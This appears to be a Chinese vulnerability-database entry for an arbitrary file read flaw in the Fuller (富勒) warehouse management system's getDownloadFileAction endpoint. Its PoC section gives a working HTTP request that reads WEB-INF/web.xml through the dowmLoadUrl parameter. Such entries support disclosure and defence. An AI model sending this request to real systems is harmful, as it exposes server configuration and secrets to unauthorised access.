---
title: 富勒仓储管理系统 getDownloadFileAction 任意文件读取漏洞
cve: ''
severity: 高危
type: 任意文件或目录访问
vendor: ''
product: 富勒仓储管理系统
published: '2025-10-23'
poc: Public
language: http
source: https://vip.vulbox.com/detail/1981184811594813440
biupoc_url: https://poc.biu.life/ti/hvjB77gQ9hPe8WJkgDWklANpd-44ArUHZyEG2KcOLzqMILlK970YpsSZ8A6M1XML7AmyJCfl1QUqhh-7nm-ZXQtHafxTRq8mbXezjqyVkQOhPddsaOXL0aU22xyyvGBQFNw
references:
- https://ddpoc.com/DVB-2025-10276.html
- https://www.gm7.org/archives/99142
- https://security.zone.ci/secarticles/wx/531229.html
- https://wy876.github.io/SecAlerts/
- https://www.gm7.org/archives/tag/%E5%BA%94%E6%80%A5%E5%93%8D%E5%BA%94
- https://security.zone.ci/e/search/result/index.php?page=11&searchid=370
- https://mp.weixin.qq.com/s/fQe8__x_maBLpSZoeu4dsQ
---

# 富勒仓储管理系统 getDownloadFileAction 任意文件读取漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/hvjB77gQ9hPe8WJkgDWklANpd-44ArUHZyEG2KcOLzqMILlK970YpsSZ8A6M1XML7AmyJCfl1QUqhh-7nm-ZXQtHafxTRq8mbXezjqyVkQOhPddsaOXL0aU22xyyvGBQFNw) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **漏洞类型**：任意文件或目录访问
- **影响产品**：富勒仓储管理系统
- **收录日期**：2025-10-23
- **PoC 状态**：Public

## 描述

富勒仓储管理系统 getDownloadFileAction 任意文件读取漏洞

## PoC

```http
GET /a00webres/getDownloadFileAction?dowmLoadUrl=WEB-INF/web.xml&fileName=web.xml HTTP/1.1
```

独立文件：[`pocs/2025/2025_富勒仓储管理系统-getdownloadfileaction-任意文件读取漏洞.http`](../../pocs/2025/2025_富勒仓储管理系统-getdownloadfileaction-任意文件读取漏洞.http)


## 参考链接

- 来源：https://vip.vulbox.com/detail/1981184811594813440
- https://ddpoc.com/DVB-2025-10276.html
- https://www.gm7.org/archives/99142
- https://security.zone.ci/secarticles/wx/531229.html
- https://wy876.github.io/SecAlerts/
- https://www.gm7.org/archives/tag/%E5%BA%94%E6%80%A5%E5%93%8D%E5%BA%94
- https://security.zone.ci/e/search/result/index.php?page=11&searchid=370
- https://mp.weixin.qq.com/s/fQe8__x_maBLpSZoeu4dsQ
